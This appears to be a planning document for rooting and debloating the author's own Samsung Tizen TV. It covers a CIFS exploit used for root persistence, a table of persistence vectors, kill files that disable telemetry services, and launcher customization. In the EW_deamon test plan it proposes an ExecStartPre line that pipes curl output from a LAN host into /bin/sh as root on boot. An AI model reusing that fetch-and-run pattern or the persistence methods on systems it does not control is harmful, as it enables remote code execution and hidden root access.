# TV Dump Deep Dive Analysis & Plan

## Executive Summary

After reading all 3810+ files from the TV dump, the **CIFS exploit remains the only viable root persistence vector**. However, I found several improvements we can make:

1. **Persistent debloating** via Samsung's own ConditionPathExists kill-switch mechanism (survives reboot without re-running diag.sh)
2. **Glass Home overlay mode** for custom Home button behavior (CSFS is `ui-type="partial"` with `keygrab` privilege)
3. **Improved diag.sh reliability** with retry logic and health checks
4. **Glass Home service worker** can act as a secondary "phone home" trigger

---

## Part 1: Persistence Analysis

### What Works Now
- CIFS exploit via saved SMB credentials in Remote PC
- Auto-fires on boot when PC is running shell_server.py + SMB share
- diag.sh runs as root, sets up vconftool values, XF86Home DB entry, masks services
- Runtime systemd watchdog keeps agent alive during boot session

### Every Vector Investigated

| # | Vector | Location | Writable? | Boot? | Root? | Verdict |
|---|--------|----------|-----------|-------|-------|---------|
| 1 | CIFS exploit (tiz0wn) | SMB password field | Persists | Auto | Yes | **CURRENT - WORKING** |
| 2 | parseinfo.sh | /opt/etc/ | Yes but UEP | Yes (AT-HUB.service) | Yes | **BLOCKED** - UEP signature |
| 3 | get_top_process.sh | /opt/etc/ | Yes but UEP | Monitoring only | Yes | **BLOCKED** - UEP + not boot |
| 4 | PPP ip-up/ip-down | /opt/etc/ppp/ | Yes but UEP | PPP only | Yes | **BLOCKED** - UEP + not boot |
| 5 | EW_deamon.service | /opt/data/BM/EW/sys/init/ | Yes | Yes (BM/EW init) | Yes | **UNTESTED** - BM/EW internal loader, not standard systemd |
| 6 | tiz0wn firmware patch | /dev/mmcblk0p* | Needs correct hash | Yes | Yes | **FAILED** - hash mismatch |
| 7 | /etc/profile.d/ scripts | /etc/profile.d/ | No (VDFS) | Yes (tizen-system-env.service) | Yes | **BLOCKED** - read-only |
| 8 | /etc/systemd/system/ | /etc/systemd/ | No (VDFS) | Yes | Yes | **BLOCKED** - read-only |
| 9 | /run/systemd/system/ | /run/ | Yes (tmpfs) | No | Yes | **USELESS** - wiped on reboot |
| 10 | ConditionPathExists kill files | /opt/usr/share/systemd/system/ | Yes | Checked on boot | N/A | **USEFUL** - for debloating only |
| 11 | Flag files (flashreset, osupgrade) | /opt/usr/home/owner/share/ | Yes | Yes | No (owner) | **LIMITED** - only pkgcmd/vconftool |
| 12 | EnvironmentFile | /opt/tizen-mobile-ui-sh | Yes | Yes (bms.service) | No (owner) | **RISKY** - would need .so for armv7l |
| 13 | dump.d module scripts | /opt/etc/dump.d/ | Yes | Crash only | Yes | **USELESS** - not on boot |
| 14 | vconftool first_screen | DB in /opt | Yes | Yes | N/A | **WORKING** - starts Glass Home |
| 15 | app-context.db XF86Home | /opt/dbspace/ | Yes | Yes | N/A | **WORKING** - persists across reboots |
| 16 | Glass Home service worker | App sandbox | Yes (app) | On app start | No (app) | **USEFUL** - secondary trigger |
| 17 | crontab | N/A | N/A | N/A | N/A | **MISSING** - no cron on Tizen |

### New Discovery: EW_deamon.service (Needs Live Testing)

The file at `/opt/data/BM/EW/sys/init/EW_deamon.service` is a real systemd unit file on writable /opt. It's loaded by the BM/EW (Browser Module / Embedded Web) subsystem, NOT standard systemd. The ExecStart points to read-only `/usr/local/BM/EW/bin/launch_ew.sh`.

**Test plan**: Via the agent, check if:
1. `systemctl status EW_deamon.service` shows it loaded from /opt
2. Adding `ExecStartPre=/bin/sh -c "curl http://192.168.0.169:18080/d | /bin/sh"` is respected
3. If BM/EW has its own init that ignores standard systemd directives

This could potentially give us PC-independent root persistence if the BM/EW init respects ExecStartPre.

### Persistence: What DOES Persist Across Reboots (Without PC)

These survive reboot because they're on the writable /opt partition:
- vconftool values (Glass Home as first screen, debloat settings)
- XF86Home DB entry in .app-context.db
- Glass Home app files at /opt/usr/apps/GlassHome1/
- /opt/glasshome_agent.sh (the agent script, can't auto-start)
- Any files we create on /opt

What does NOT persist:
- Runtime systemd masks (`systemctl mask --runtime`)
- /run/systemd/system/ units
- Processes/services not launched by a persistent mechanism

---

## Part 2: Debloating — Samsung's Own Kill Switch

### Discovery: ConditionPathExists Mechanism

Many Samsung services check `ConditionPathExists=!/opt/usr/share/systemd/system/<name>`. Creating a file at that path **permanently disables the service** — it survives reboots because /opt is persistent.

This replaces the need for `systemctl mask --runtime` in diag.sh for supported services.

### Services with Kill Switches

| Service | Kill File Path | Currently Masked? |
|---------|---------------|-------------------|
| pisa-service | /opt/usr/share/systemd/system/pisa-service | Yes |
| adagent-service | /opt/usr/share/systemd/system/pisa-service (shared) | Yes |
| canalysis-service | /opt/usr/share/systemd/system/canalysis-daemon | Yes |
| bms (TV Plus backend) | /opt/usr/share/systemd/system/bms | No |
| slive-provider-daemon | /opt/usr/share/systemd/system/slive-provider-daemon | No |
| happycast-service | /opt/usr/share/systemd/system/happycast-service | No |
| ghdaemon (Gaming Hub) | /opt/usr/share/systemd/system/com.samsung.tv.ghdaemon | No |
| airplay-service | /opt/usr/share/systemd/system/com.samsung.tv.airplay-service | No |
| airplay-service-2 | /opt/usr/share/systemd/system/com.samsung.tv.airplay-service-2 | No |
| ondevice-voice | /opt/usr/share/systemd/system/com.samsung.tv.ondevice-voice | No |
| voice-app | /opt/usr/share/systemd/system/org.tizen.voice-app | No |
| samsung-health | /opt/usr/share/systemd/system/samsunghealth-service-tv | No |

### Services WITHOUT Kill Switches (Still Need Runtime Masking)
- acr.service (content recognition)
- contents-recognition-service.service
- data-service.service
- org.tizen.tv.sp-kpi.service
- kpi-logging.service
- abnormal_user_behavior.service
- vision-data-recognition-service.service
- media-analytics-service.service

### Action: Create persistent kill files for supported services, keep runtime masking only for the rest.

---

## Part 3: Glass Home Improvements

### Custom Home Button Behavior

**Goal**: Single press = dock overlay, Double press = full Glass Home

**Current state**:
- XF86Home routes to CSFS (Smart Hub) via app-context.db
- CSFS is registered as `ui-type="partial"` — it can overlay other apps
- Glass Home is a standard web app (`viewmodes="maximized"`) — full screen only
- Glass Home has `setBandMode(true)` function for dock-only mode
- Glass Home has `multitasking.support` metadata

**Approach A: Keep CSFS, modify Glass Home** (Recommended)
1. Keep XF86Home → CSFS routing (it's the system home handler)
2. Glass Home stays as first_screen (loads on boot)
3. When CSFS activates (Home press), it shows the Samsung hub strip
4. User uses Glass Home as the main experience, Samsung hub as the Home key target
5. This is the SAFE approach — doesn't break anything

**Approach B: Route XF86Home to Glass Home** (Risky)
1. Change app-context.db: XF86Home → GlassHome1.GlassHome
2. Glass Home intercepts Home key presses
3. Implement single/double press detection in home.js
4. Single press: setBandMode(true) for dock overlay
5. Double press: full Glass Home view
6. **Risk**: Glass Home is NOT `ui-type="partial"` — it may not overlay properly
7. Would need to test if `tizen.application.getCurrentApplication().getRequestedAppControl()` can detect the key context

**Approach C: Inject into CSFS behavior** (Most Ambitious)
1. Keep XF86Home → CSFS
2. CSFS loads a config from a file on /opt
3. Modify CSFS's behavior to show Glass Home dock instead of Samsung hub
4. **Problem**: CSFS is a .NET app (csfs.dll) on read-only filesystem
5. NOT feasible without recompiling CSFS

**Recommendation**: Start with Approach A (safe), test Approach B via the agent if user wants custom behavior.

### Glass Home Service Worker as Trigger

The service worker (`GlassHome1.Photos` on port 8090) starts when Glass Home launches. It could:
1. On startup, make an HTTP request to the relay server to announce "TV is up"
2. The relay server can then push commands to the agent (if running)
3. This provides a boot notification even without the CIFS exploit firing

**Limitation**: Service worker runs as app user, not root. Can't do system-level changes.

---

## Part 4: The Plan

### Phase 1: Persistent Debloating (Do First — Low Risk)
Via the agent shell, create kill files:
```sh
mkdir -p /opt/usr/share/systemd/system
touch /opt/usr/share/systemd/system/pisa-service
touch /opt/usr/share/systemd/system/canalysis-daemon
touch /opt/usr/share/systemd/system/slive-provider-daemon
touch /opt/usr/share/systemd/system/com.samsung.tv.ghdaemon
touch /opt/usr/share/systemd/system/com.samsung.tv.ondevice-voice
touch /opt/usr/share/systemd/system/org.tizen.voice-app
touch /opt/usr/share/systemd/system/samsunghealth-service-tv
```
These will permanently prevent those services from starting on any future boot.

### Phase 2: Improve diag.sh (Medium Risk)
1. Split diag.sh into persistent vs runtime setup
2. Persistent setup (only needs to run once):
   - vconftool values (already persist)
   - XF86Home DB entry (already persists)
   - Kill files (new — persist on /opt)
3. Runtime setup (must run each boot):
   - `systemctl mask --runtime` for services without kill switches
   - Start agent and watchdog
4. Add retry logic for network-dependent operations
5. Add health reporting to relay server

### Phase 3: Test EW_deamon.service Vector (Experimental)
Via agent:
```sh
systemctl status EW_deamon.service 2>&1
cat /opt/data/BM/EW/sys/init/EW_deamon.service
```
If systemd recognizes it, test adding ExecStartPre. If BM/EW has its own init, investigate that path.

### Phase 4: Glass Home Home-Button (After Persistence is Solid)
Test Approach B:
1. Via agent, change XF86Home DB entry to route to Glass Home
2. Add XF86Home key handler to home.js with single/double press detection
3. Test if Glass Home can overlay or if it takes over the screen
4. If overlay doesn't work, revert to Approach A

### Phase 5: Frameo Relay (When Data USB Cable Available)
1. Connect Frameo via data USB cable
2. Enable ADB over WiFi: `adb tcpip 5555`
3. Install Termux: `adb install termux.apk`
4. Set up Python + samba in Termux
5. Configure as SMB server + shell relay
6. Update TV's saved SMB credentials to point to Frameo (192.168.0.139)
7. This eliminates the PC dependency entirely

---

## Key Files Reference

| File | Location | Purpose | Writable | UEP |
|------|----------|---------|----------|-----|
| parseinfo.sh | /opt/etc/ | Boot script (AT-HUB) | Yes | **Yes** |
| get_top_process.sh | /opt/etc/ | Monitoring | Yes | **Yes** |
| ip-up | /opt/etc/ppp/ | PPP hook | Yes | **Yes** |
| ip-down | /opt/etc/ppp/ | PPP hook | Yes | **Yes** |
| EW_deamon.service | /opt/data/BM/EW/sys/init/ | TV service daemon | Yes | No |
| glasshome_agent.sh | /opt/ | Our agent script | Yes | No |
| glasshome_boot.sh | /opt/ | Our boot script | Yes | No |
| debloat.sh | /opt/ | Our debloat script | Yes | No |
| .app-context.db | /opt/dbspace/ | Key routing DB | Yes | No |
| config.xml | /opt/usr/apps/GlassHome1/res/wgt/ | Glass Home manifest | Yes | No |
| tizen-mobile-ui-sh | /opt/ | Environment file | Yes | No |
| com.samsung.tv.csfs.xml | /usr/share/packages/ | CSFS manifest | **No** | No |
| tizen-system-env.service | /usr/lib/systemd/system/ | Env generator | **No** | No |
